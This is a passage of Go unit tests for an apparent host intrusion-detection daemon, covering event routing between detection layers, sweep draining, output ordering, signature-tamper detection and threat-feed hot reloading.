	if fresh, _ := f.d.join(); len(fresh) != 0 {
		t.Fatalf("raised again: %+v", fresh)
	}
}

// Overflow means events were lost, which can include a change to what runs at boot.
// A file landing is a change to what can run and what runs at boot, so it wakes
// the process and persistence layers. It is not a change to this host's sockets
// or to its decoys, so it must not wake those two: answering every event in a
// startup directory with four full host reads is the difference between hearing
// a change and drowning in it. The two it must wake are asserted; the two it must
// not are asserted absent, which is the half a narrower wakeup could easily lose.
func TestAFileEventWakesOnlyWhatItCanAffect(t *testing.T) {
	f := newFixture(t)

	// A startup path is not a drop zone, so it is the case that wakes. The path
	// is only routed — nothing is read and nothing exists — so the test does not
	// depend on what this host actually carries in /etc.
	target := "/etc/cron.d/newjob"
	if isDropZone(target) {
		t.Fatalf("%s is treated as a drop zone, so this test proves nothing", target)
	}

	f.d.enqueue(target)
	for _, w := range []struct {
		name string
		ch   wakeup
		want bool
	}{
		{"process", f.d.wakeProcess, true},
		{"persistence", f.d.wakePersistence, true},
		{"network", f.d.wakeNetwork, false},
		{"canary", f.d.wakeCanary, false},
	} {
		if got := drained(w.ch); got != w.want {
			t.Errorf("%s was woken=%v, want %v", w.name, got, w.want)
		}
	}

	// And a path inside a drop zone — a new file to read, not a change to what
	// runs — wakes neither, which is what keeps /tmp busy without a cost.
	f.d.enqueue("/tmp/somewhere/newfile")
	for _, w := range []struct {
		name string
		ch   wakeup
	}{
		{"process", f.d.wakeProcess},
		{"persistence", f.d.wakePersistence},
		{"network", f.d.wakeNetwork},
		{"canary", f.d.wakeCanary},
	} {
		if drained(w.ch) {
			t.Errorf("%s was woken by a drop-zone file, want silent", w.name)
		}
	}
}

// drained reports whether a wakeup has a pending fire, consuming it.
func drained(w wakeup) bool {
	select {
	case <-w:
		return true
	default:
		return false
	}
}

func TestOverflowWakesTheHostLayers(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, true
	dir := t.TempDir()
	f.d.roots = []string{dir}
	f.d.requestSweep()
	f.d.wakeHostLayers()
	select {
	case <-f.d.wakeSweep:
	default:
		t.Fatal("no sweep requested")
	}
	select {
	case <-f.d.wakePersistence:
	default:
		t.Fatal("the audit was not woken")
	}
}

func TestOnceDrainsEverythingInOnePass(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	dir := t.TempDir()
	const n = 300 // more than one old per-cycle batch would matter for; the point is one pass
	for i := range n {
		if err := os.WriteFile(filepath.Join(dir, fmt.Sprintf("s%d.php", i)), []byte(fixtureShell), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	f.d.roots = []string{dir}
	f.d.sweepDue.Store(true)
	if got := f.d.cycle(); len(got) != n {
		t.Fatalf("%d incidents from %d files", len(got), n)
	}
	if f.d.queue.size() != 0 {
		t.Fatal("left work queued")
	}
}

// A synchronous run's output is compared by scripts, so it stays strongest first
// even though the incidents are handled at once.
func TestOnceOutputKeepsItsOrder(t *testing.T) {
	f := newFixture(t)
	f.d.process, f.d.persistence = false, false
	dir := t.TempDir()
	var files []string
	for i := range 40 {
		p := filepath.Join(dir, fmt.Sprintf("s%02d.php", i))
		if err := os.WriteFile(p, []byte(fixtureShell), 0o644); err != nil {
			t.Fatal(err)
		}
		files = append(files, p)
		f.d.enqueue(p)
	}
	got := f.d.cycle()
	var printed []string
	for _, line := range strings.Split(strings.TrimSpace(f.out.String()), "\n") {
		var v struct{ Incident correlate.Incident }
		if err := json.Unmarshal([]byte(line), &v); err != nil {
			t.Fatal(err)
		}
		printed = append(printed, v.Incident.ID)
	}
	if len(printed) != len(got) || len(got) != len(files) {
		t.Fatalf("%d printed, %d returned", len(printed), len(got))
	}
	for i := range got {
		if printed[i] != got[i].ID {
			t.Fatalf("position %d differs from the returned order", i)
		}
	}
}

// A baseline recorded now and content unchanged is silent; editing the content
// is detection content having been tampered with — T1562.001 — and must raise
// a confirmed self-layer incident the operator sees.
func TestDefendSelftestLayerCatchesTamper(t *testing.T) {
	f := newFixture(t)
	dbPath := filepath.Join(f.dir, "signatures.txt")
	if err := os.WriteFile(dbPath, []byte("sha256:deadbeef threat\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	m, err := selftest.Compute([]selftest.Resource{{Name: "signatures", Path: dbPath}})
	if err != nil {
		t.Fatal(err)
	}
	manifest := filepath.Join(f.dir, "integrity.json")
	if err := selftest.WriteManifest(manifest, m); err != nil {
		t.Fatal(err)
	}
	f.d.selftestManifest, f.d.selftestInterval = manifest, time.Hour

	if got := f.d.cycle(); len(got) != 0 {
		t.Fatalf("intact content must be silent: %+v", got)
	}
	if err := os.WriteFile(dbPath, []byte("# gutted\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	got := f.d.cycle()
	if len(got) != 1 || !got[0].Confirmed || !hasLayer(got[0], correlate.LayerSelf) {
		t.Fatalf("tamper must confirm on the self layer: %+v", got)
	}
}

// The feed layer re-reads from disk, so operators who refresh the feed while
// the daemon runs do not have to restart it.
func TestDefendFeedHotReloads(t *testing.T) {
	f := newFixture(t)
	feed := filepath.Join(f.dir, "feed.txt")
	if err := os.WriteFile(feed, []byte("1.2.3.4\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	f.d.feedPath = feed
	f.d.feedLayer()
	first := f.d.feed.Load()
	if first == nil || first.Count() == 0 {
		t.Fatal("initial feed load produced nothing")
	}
	if err := os.WriteFile(feed, []byte("1.2.3.4\n5.6.7.8\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	f.d.feedLayer()
	second := f.d.feed.Load()
	if second == nil || second == first {
		t.Fatal("the feed pointer must have been replaced")
	}
	if second.Count() <= first.Count() {
		t.Fatalf("the new feed should have more indicators: before=%d after=%d", first.Count(), second.Count())
	}
}

// The selftest layer must stay a quiet no-op when no baseline is present on
// the host: that is an install without `cau selftest --record`, not a tamper.
func TestDefendSelftestSilentWithoutBaseline(t *testing.T) {
	f := newFixture(t)
	if got := f.d.cycle(); len(got) != 0 {
		t.Fatalf("no baseline must be silent: %+v", got)
	}
	f.d.selftestLayer()
	f.d.mu.Lock()
	n := len(f.d.views[viewSelftest])
	f.d.mu.Unlock()
	if n != 0 {
		t.Fatalf("no baseline must publish no signals, got %d", n)
	}
}
